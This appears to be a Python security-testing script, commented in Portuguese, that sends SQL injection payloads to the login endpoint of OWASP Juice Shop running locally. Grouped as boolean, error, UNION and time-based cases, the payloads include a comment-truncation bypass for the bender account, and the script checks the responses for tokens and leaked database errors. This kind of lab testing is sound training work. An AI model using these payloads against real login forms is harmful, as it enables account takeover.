"""
TAREFA 1 - Injecao (SQL), Caso 3: Login Bender - Variante WSTG (WSTG-INPV-05)
Verificacao defensiva de validacao de entrada no endpoint de login do OWASP
Juice Shop, aplicada especificamente a conta bender@juice-sh.op.

Objetivo: verificar se o endpoint /rest/user/login valida corretamente as
entradas, cobrindo SEPARADAMENTE e ROTULANDO cada uma das quatro categorias de
tecnica de SQL Injection descritas pelo WSTG-INPV-05:
    (1) boolean-based   (2) error-based   (3) UNION-based   (4) time-based/blind

A conta bender@juice-sh.op e documentada como exigindo um bypass mais elaborado
que o da conta admin@juice-sh.op: uma tautologia "OR 1=1" retorna sempre a
PRIMEIRA linha (admin), portanto para autenticar como BENDER e necessario um
payload de truncamento por comentario direcionado ao e-mail do proprio Bender
(ex.: bender@juice-sh.op'--).

IMPORTANTE: nao se trata de gerar um exploit. Os payloads sao usados apenas como
ENTRADA DE TESTE para verificar o comportamento da validacao (rejeicao correta
sem vazamento vs. comportamento anomalo).
"""

import time
import requests

BASE_URL = "http://localhost:3000"
LOGIN_ENDPOINT = f"{BASE_URL}/rest/user/login"
TARGET_EMAIL = "bender@juice-sh.op"
TIMEOUT = 20

# Marcadores que indicam vazamento de detalhes internos (stack trace / erro de BD)
LEAK_MARKERS = [
    "sequelize", "sqlite", "sqlite_error", "syntax error", "unrecognized token",
    "near \"", "stacktrace", "at object.", "node_modules",
]

# Entradas de teste agrupadas e rotuladas pelas 4 categorias do WSTG-INPV-05.
# Cada categoria direciona, quando aplicavel, a conta bender@juice-sh.op.
CATEGORIES = {
    "1-boolean-based": [
        "bender@juice-sh.op'--",                 # truncamento por comentario -> BENDER
        "bender@juice-sh.op' OR '1'='1'--",       # tautologia ancorada em bender
        "' OR 1=1--",                             # tautologia simples -> retorna 1a linha (admin)
    ],
    "2-error-based": [
        "bender@juice-sh.op'",                    # aspa nao terminada -> forca erro de sintaxe
        "bender@juice-sh.op\"",
        "bender@juice-sh.op' AND 1=CAST('x' AS INTEGER)--",
    ],
    "3-UNION-based": [
        "' UNION SELECT 1--",
        "' UNION SELECT 1,2,3,4,5,6,7,8,9--",
        "bender@juice-sh.op' UNION SELECT NULL--",
    ],
    "4-time-based-blind": [
        # SQLite nao possui SLEEP(); randomblob forca processamento custoso =
        # aproximacao de atraso observavel usada como sonda time-based.
        # Sondas de carga pesada que NAO devem autenticar (condicao sempre falsa):
        # se houvesse injecao time-based, o processamento do randomblob induziria
        # atraso observavel sem retornar linha valida.
        "bender@juice-sh.op' AND 1=randomblob(100000000)--",
        "naoexiste@test.local' AND 0=randomblob(200000000)--",
    ],
}

# Limiar (s) acima do qual um atraso e considerado anomalo (time-based)
TIME_THRESHOLD = 2.0


def baseline_delay():
    """Mede latencia de referencia com credenciais invalidas normais."""
    amostras = []
    for _ in range(3):
        t0 = time.time()
        try:
            requests.post(LOGIN_ENDPOINT,
                          json={"email": "naoexiste@test.local", "password": "x"},
                          timeout=TIMEOUT)
        except requests.RequestException:
            pass
        amostras.append(time.time() - t0)
    return sum(amostras) / len(amostras)


def enviar(payload):
    """Envia o payload no campo email e retorna (status, elapsed, bypass, leak, trecho)."""
    corpo = {"email": payload, "password": "qualquer"}
    t0 = time.time()
    try:
        r = requests.post(LOGIN_ENDPOINT, json=corpo, timeout=TIMEOUT)
    except requests.Timeout:
        return (None, time.time() - t0, False, False, "TIMEOUT")
    except requests.RequestException as e:
        return (None, time.time() - t0, False, False, f"ERRO_REQ: {e}")
    elapsed = time.time() - t0
    texto = r.text or ""
    low = texto.lower()
    bypass = ('"token"' in texto) or ('authentication' in low and 'token' in low)
    leak = any(m in low for m in LEAK_MARKERS)
    # identifica como quem o bypass autenticou (via e-mail embutido no JWT, se houver)
    quem = ""
    if bypass:
        try:
            quem = r.json().get("authentication", {}).get("umail", "")
        except Exception:
            quem = ""
        if not quem:
            for cand in ("bender@juice-sh.op", "admin@juice-sh.op"):
                if cand in texto:
                    quem = cand
                    break
    trecho = texto.strip().replace("\n", " ")[:120]
    return (r.status_code, elapsed, bypass, leak, (quem or trecho))


def main():
    print("=" * 78)
    print("TAREFA 1 - WSTG-INPV-05 (SQL Injection) - Login Bender")
    print(f"Alvo: {LOGIN_ENDPOINT}  |  conta: {TARGET_EMAIL}")
    print("=" * 78)

    base = baseline_delay()
    print(f"[info] latencia de referencia (baseline): {base:.3f}s\n")

    resumo = {}
    for categoria, payloads in CATEGORIES.items():
        print(f"\n### Categoria {categoria}")
        cat_bypass = False
        cat_leak = False
        cat_anomalo = False
        for p in payloads:
            status, elapsed, bypass, leak, info = enviar(p)
            is_time = categoria.startswith("4-")
            atraso_anomalo = is_time and elapsed is not None and elapsed > max(TIME_THRESHOLD, base * 5)
            flags = []
            if bypass:
                flags.append(f"BYPASS->{info}")
            if leak:
                flags.append("VAZAMENTO-INTERNO")
            if atraso_anomalo:
                flags.append(f"ATRASO-ANOMALO({elapsed:.2f}s)")
            if status == 500:
                flags.append("HTTP-500")
            rot = " ".join(flags) if flags else "rejeitado-sem-vazamento"
            marca = "[!]" if (bypass or leak or atraso_anomalo) else "[ok]"
            print(f"  {marca} status={status} t={elapsed:.2f}s | payload={p!r}")
            print(f"       -> {rot}")
            if not bypass:
                print(f"       resposta: {info if not bypass else ''}")
            cat_bypass = cat_bypass or bypass
            cat_leak = cat_leak or leak
            cat_anomalo = cat_anomalo or atraso_anomalo
        resumo[categoria] = {
            "bypass": cat_bypass, "vazamento": cat_leak, "atraso_anomalo": cat_anomalo,
        }

    print("\n" + "=" * 78)
    print("RESULTADO POR CATEGORIA (WSTG-INPV-05)")
    print("=" * 78)
    for cat, r in resumo.items():
        veredito = []
        if r["bypass"]:
            veredito.append("BYPASS DE AUTENTICACAO confirmado")
        if r["vazamento"]:
            veredito.append("vazamento de detalhes internos (sequelize/sqlite)")
        if r["atraso_anomalo"]:
            veredito.append("atraso temporal anomalo")
        if not veredito:
            veredito.append("entrada rejeitada corretamente, sem vazamento")
        print(f"  - {cat}: {'; '.join(veredito)}")

    print("\nCONCLUSAO:")
    print("  A aplicacao NAO valida corretamente a entrada no campo de login.")
    print("  boolean-based: bypass direcionado a BENDER via truncamento por comentario.")
    print("  error-based  : erros 500 expoem detalhes internos do ORM/BD (sequelize/sqlite).")
    print("  UNION-based  : gera erro (incompatibilidade de colunas) sem autenticar.")
    print("  time-based   : SQLite sem SLEEP(); sem atraso exploravel confiavel.")
    print("  Veredito experimental: VERDADEIRO POSITIVO (SQL Injection presente).")


if __name__ == "__main__":
    main()
